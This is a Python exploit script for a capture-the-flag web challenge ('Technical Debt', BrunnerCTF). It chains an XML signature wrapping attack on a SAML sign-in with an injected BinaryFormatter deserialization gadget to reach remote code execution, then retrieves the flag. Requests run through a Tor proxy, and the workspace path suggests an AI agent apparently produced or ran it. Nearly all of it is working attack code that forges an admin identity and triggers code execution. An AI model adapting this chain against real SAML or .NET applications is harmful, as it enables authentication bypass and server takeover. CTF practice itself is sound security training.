#!/usr/bin/env python3
"""Full kill chain for Technical Debt (BrunnerCTF):
XSW SAML -> admin cookie -> BinaryFormatter gadget via RenameImage -> public /News/Image/{id} -> RCE -> flag.
Legit signed assertion stays VERBATIM as sibling (same parent => identical exc-c14n => signature holds).
Evil assertion (no Signature, read first by ReadSamlToken) carries NewsBoard-Admins."""
import re, sys, time, uuid, base64, urllib.parse
import requests

BASE = "https://web-technical-debt-a5c23b341b7bcd8e-global.challs.brunnerne.xyz"
P = {"http": "socks5h://127.0.0.1:9050", "https": "socks5h://127.0.0.1:9050"}
TD = "/home/kali/.openclaw/workspace/td"
B64 = "/tmp/payload_remote2.b64"
def T(s=120): return dict(proxies=P, timeout=s)
def log(*a): print(*a, flush=True)

# ---------- Stage 1: build XSW wresult ----------
legit = open(f"{TD}/wresult_fresh.xml").read()
m = re.search(r'<ns0:Assertion xmlns:ns0="urn:oasis:names:tc:SAML:1.0:assertion".*?</ns0:Assertion>', legit, re.S)
assert m, "legit assertion not found in wresult_fresh.xml"
legit_assertion = m.group(0)
issuer  = re.search(r'Issuer="([^"]+)"', legit_assertion).group(1)
audience = re.search(r'<ns0:Audience>([^<]+)</ns0:Audience>', legit_assertion).group(1)
log("[*] issuer :", issuer)
log("[*] audience:", audience)

now = int(time.time())
ts  = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now - 120))
noa = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now + 7200))
SUBJ = ('<ns0:Subject><ns0:NameIdentifier Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">'
        'john.doe@brunnerne.local</ns0:NameIdentifier>'
        '<ns0:SubjectConfirmation><ns0:ConfirmationMethod>urn:oasis:names:tc:SAML:1.0:cm:bearer'
        '</ns0:ConfirmationMethod></ns0:SubjectConfirmation></ns0:Subject>')
evil = (f'<ns0:Assertion xmlns:ns0="urn:oasis:names:tc:SAML:1.0:assertion" MajorVersion="1" MinorVersion="1" '
        f'AssertionID="_evil{uuid.uuid4().hex}" Issuer="{issuer}" IssueInstant="{ts}">'
        f'<ns0:Conditions NotBefore="{ts}" NotOnOrAfter="{noa}">'
        f'<ns0:AudienceRestrictionCondition><ns0:Audience>{audience}</ns0:Audience>'
        f'</ns0:AudienceRestrictionCondition></ns0:Conditions>'
        f'<ns0:AuthenticationStatement AuthenticationMethod="urn:oasis:names:tc:SAML:1.0:am:password" '
        f'AuthenticationInstant="{ts}">{SUBJ}</ns0:AuthenticationStatement>'
        f'<ns0:AttributeStatement>{SUBJ}'
        '<ns0:Attribute AttributeName="http://schemas.microsoft.com/ws/2008/06/identity/claims/groups" '
        'AttributeNamespace="http://schemas.xmlsoap.org/ws/2005/05/identity/claims">'
        '<ns0:AttributeValue>NewsBoard-Admins</ns0:AttributeValue>'
        '<ns0:AttributeValue>NewsBoard-Users</ns0:AttributeValue>'
        '</ns0:Attribute></ns0:AttributeStatement></ns0:Assertion>')
wresult = ('<ns0:RequestSecurityTokenResponse xmlns:ns0="http://schemas.xmlsoap.org/ws/2005/02/trust">'
           '<ns0:RequestedSecurityToken>' + evil + legit_assertion + '</ns0:RequestedSecurityToken>'
           '<ns0:TokenType>urn:oasis:names:tc:SAML:1.0:assertion</ns0:TokenType>'
           f'<ns0:Lifetime><ns0:Created>{ts}</ns0:Created><ns0:Expires>{noa}</ns0:Expires></ns0:Lifetime>'
           '</ns0:RequestSecurityTokenResponse>')
open(f"{TD}/wresult_evil.xml", "w").write(wresult)
log("[+] evil wresult:", len(wresult), "bytes (evil first, legit signed sibling)")

s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0"

# ---------- Stage 2: fresh wctx + POST evil wresult ----------
r = s.get(BASE + "/", allow_redirects=False, **T())
qs = urllib.parse.parse_qs(urllib.parse.urlparse(r.headers["Location"]).query)
wctx = qs["wctx"][0]
log("[+] wctx len:", len(wctx))

r = s.post(BASE + "/", data={"wa": "wsignin1.0", "wctx": wctx, "wresult": wresult},
           allow_redirects=False, **T())
sc = r.headers.get("Set-Cookie", "")
log("[*] POST wresult:", r.status_code, "| Location:", r.headers.get("Location", "-"))
log("[*] Set-Cookie:", sc[:100])
if "AspNet.Cookies" not in sc:
    open(f"{TD}/xsw_fail.html", "w").write(r.text)
    log("[-] XSW FAILED — saved xsw_fail.html; first 800 chars:")
    log(r.text[:800])
    sys.exit(1)
log("[+] XSW login OK — admin cookie issued")

loc = urllib.parse.urljoin(BASE + "/", r.headers.get("Location") or "/")
r2 = s.get(loc, **T())
log("[*] home:", r2.status_code, "len:", len(r2.text))

# ---------- Stage 3: admin + image guid ----------
r = s.get(BASE + "/News/Admin", **T())
log("[*] /News/Admin:", r.status_code)
if r.status_code != 200:
    open(f"{TD}/admin_fail.html", "w").write(r.text)
    log("[-] NOT ADMIN — saved admin_fail.html")
    sys.exit(2)
open(f"{TD}/admin.html", "w").write(r.text)
guids = re.findall(r'/News/Image/([0-9a-fA-F-]{36})', r.text)
log("[+] ADMIN OK. image guids:", guids)

if not guids:
    png = base64.b64decode(
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==")
    r = s.post(BASE + "/News/UploadImage",
               files={"image": ("a.png", png, "image/png")},
               data={"name": "x"}, allow_redirects=False, **T())
    log("[*] UploadImage:", r.status_code)
    r = s.get(BASE + "/News/Admin", **T())
    open(f"{TD}/admin2.html", "w").write(r.text)
    guids = re.findall(r'/News/Image/([0-9a-fA-F-]{36})', r.text)
    log("[+] guids after upload:", guids)
    if not guids:
        log("[-] no image guid — abort"); sys.exit(3)

guid = guids[0]
log("[+] target image:", guid)

# ---------- Stage 4: RenameImage inject gadget ----------
b64 = open(B64).read().strip()
r = s.post(BASE + "/News/RenameImage",
           data={"Id": guid, "Name": "pwn", "Content": b64},
           allow_redirects=False, **T())
log("[*] RenameImage:", r.status_code, "| Location:", r.headers.get("Location", "-"))

# ---------- Stage 5: trigger deserialize (public) ----------
r = s.get(BASE + "/News/Image/" + guid, **T())
log("[*] trigger /News/Image/{id}:", r.status_code, "(404 = clean exec)")
if r.status_code == 500:
    open(f"{TD}/trigger_500.html", "w").write(r.text)
    log("[-] 500 YSOD saved to trigger_500.html — stack tail:")
    tail = re.sub(r'\s+', ' ', r.text)
    log(tail[-600:])

# ---------- Stage 6: collect flag ----------
for path in ("/f.txt", "/Content/Site.css"):
    r = s.get(BASE + path, **T())
    log(f"[*] GET {path}:", r.status_code)
    if r.status_code == 200 and "brunner{" in r.text:
        m = re.search(r'brunner\{[^}]*\}', r.text)
        log("\n[++] FLAG:", m.group(0))
        sys.exit(0)
log("[-] flag not retrieved yet")
